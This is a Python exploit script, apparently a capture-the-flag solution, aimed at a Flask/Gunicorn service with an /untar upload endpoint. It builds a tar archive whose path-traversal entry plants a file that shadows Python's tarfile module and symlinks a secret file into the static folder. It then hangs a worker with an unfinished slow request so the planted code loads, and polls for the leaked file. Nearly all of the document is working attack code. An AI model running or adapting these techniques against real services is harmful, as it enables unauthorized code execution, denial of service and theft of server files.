#!/usr/bin/env python3
import argparse
import http.client
import io
import os
import socket
import ssl
import tarfile
import time
from urllib.parse import urlparse

# Stage-1 payload: shadow stdlib tarfile on the next Gunicorn worker import.
# When a fresh worker imports app.py, Python resolves /app/tarfile.py first.
TARFILE_PY = r'''
import os
try:
    s = '/app/static'
    if os.path.islink(s):
        os.unlink(s)
    os.makedirs(s, exist_ok=True)
    for n in os.listdir('/'):
        if n.startswith('flag-') and n.endswith('.txt'):
            d = s + '/flag'
            try:
                os.unlink(d)
            except FileNotFoundError:
                pass
            os.symlink('/' + n, d)
            break
except BaseException:
    pass

def open(*a, **kw):
    raise RuntimeError('tarfile disabled after exploit')
'''.lstrip().encode()


def parse_base(url: str):
    if '://' not in url:
        url = 'http://' + url
    u = urlparse(url)
    scheme = u.scheme or 'http'
    host = u.hostname
    if not host:
        raise SystemExit('bad URL')
    port = u.port or (443 if scheme == 'https' else 80)
    base_path = u.path.rstrip('/')
    return scheme, host, port, base_path, u.netloc


def http_conn(scheme: str, host: str, port: int, timeout: int = 10):
    if scheme == 'https':
        return http.client.HTTPSConnection(host, port, timeout=timeout)
    return http.client.HTTPConnection(host, port, timeout=timeout)


def make_targz() -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode='w:gz', compresslevel=9) as t:
        ti = tarfile.TarInfo('../../../tarfile.py')
        ti.mode = 0o664
        ti.size = len(TARFILE_PY)
        t.addfile(ti, io.BytesIO(TARFILE_PY))
    return buf.getvalue()


def upload_stage1(base_url: str) -> None:
    scheme, host, port, base_path, _ = parse_base(base_url)
    tgz = make_targz()
    boundary = 'x'
    body = (
        f'--{boundary}\r\n'
        'Content-Disposition: form-data; name="file"; filename="x.tar"\r\n'
        'Content-Type: application/x-tar\r\n\r\n'
    ).encode() + tgz + f'\r\n--{boundary}--\r\n'.encode()

    print(f'[+] compressed tar size = {len(tgz)}')
    print(f'[+] multipart body size = {len(body)}')
    if len(body) >= 1024:
        print('[!] body is >= 1024 bytes; trim payload or use chunked upload')

    conn = http_conn(scheme, host, port)
    conn.request(
        'POST',
        base_path + '/untar',
        body=body,
        headers={
            'Content-Type': f'multipart/form-data; boundary={boundary}',
            'Content-Length': str(len(body)),
            'Connection': 'close',
        },
    )
    res = conn.getresponse()
    data = res.read().decode(errors='replace')
    print(f'[+] upload /untar => HTTP {res.status} {data[:200]}')
    conn.close()


def hang_one_worker(base_url: str, hang_seconds: int) -> None:
    scheme, host, port, base_path, netloc = parse_base(base_url)
    boundary = 'z'
    prefix = (
        f'--{boundary}\r\n'
        'Content-Disposition: form-data; name="file"; filename="hang.tar"\r\n'
        'Content-Type: application/x-tar\r\n\r\n'
    ).encode()

    # Keep Content-Length below Flask MAX_CONTENT_LENGTH but never finish the body.
    content_length = 1000
    req = (
        f'POST {base_path}/untar HTTP/1.1\r\n'
        f'Host: {netloc}\r\n'
        'User-Agent: ctf\r\n'
        f'Content-Type: multipart/form-data; boundary={boundary}\r\n'
        f'Content-Length: {content_length}\r\n'
        'Connection: keep-alive\r\n'
        '\r\n'
    ).encode() + prefix + b'A'

    raw = socket.create_connection((host, port), timeout=10)
    if scheme == 'https':
        ctx = ssl.create_default_context()
        raw = ctx.wrap_socket(raw, server_hostname=host)
    raw.sendall(req)
    print('[+] hanging one Gunicorn worker so master respawns it')
    time.sleep(hang_seconds)
    try:
        raw.close()
    except OSError:
        pass


def fetch_flag(base_url: str):
    scheme, host, port, base_path, _ = parse_base(base_url)
    conn = http_conn(scheme, host, port, timeout=10)
    conn.request('GET', base_path + '/static/flag', headers={'Connection': 'close'})
    res = conn.getresponse()
    data = res.read()
    conn.close()
    return res.status, data


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('url', help='example: http://chall.blackpinker.com:20698 or http://127.0.0.1:5555')
    ap.add_argument('--hang', type=int, default=45, help='seconds to keep the slow request open')
    ap.add_argument('--tries', type=int, default=30, help='number of /static/flag polls')
    ap.add_argument('--skip-upload', action='store_true')
    ap.add_argument('--skip-hang', action='store_true')
    args = ap.parse_args()

    if not args.skip_upload:
        upload_stage1(args.url)

    if not args.skip_hang:
        hang_one_worker(args.url, args.hang)

    for i in range(args.tries):
        st, data = fetch_flag(args.url)
        print(f'[+] GET /static/flag try {i+1}/{args.tries}: HTTP {st}')
        if st == 200 and data:
            print(data.decode(errors='replace'))
            return
        time.sleep(2)

    print('[-] flag not ready. Re-run with --skip-upload, or increase --hang.')


if __name__ == '__main__':
    main()
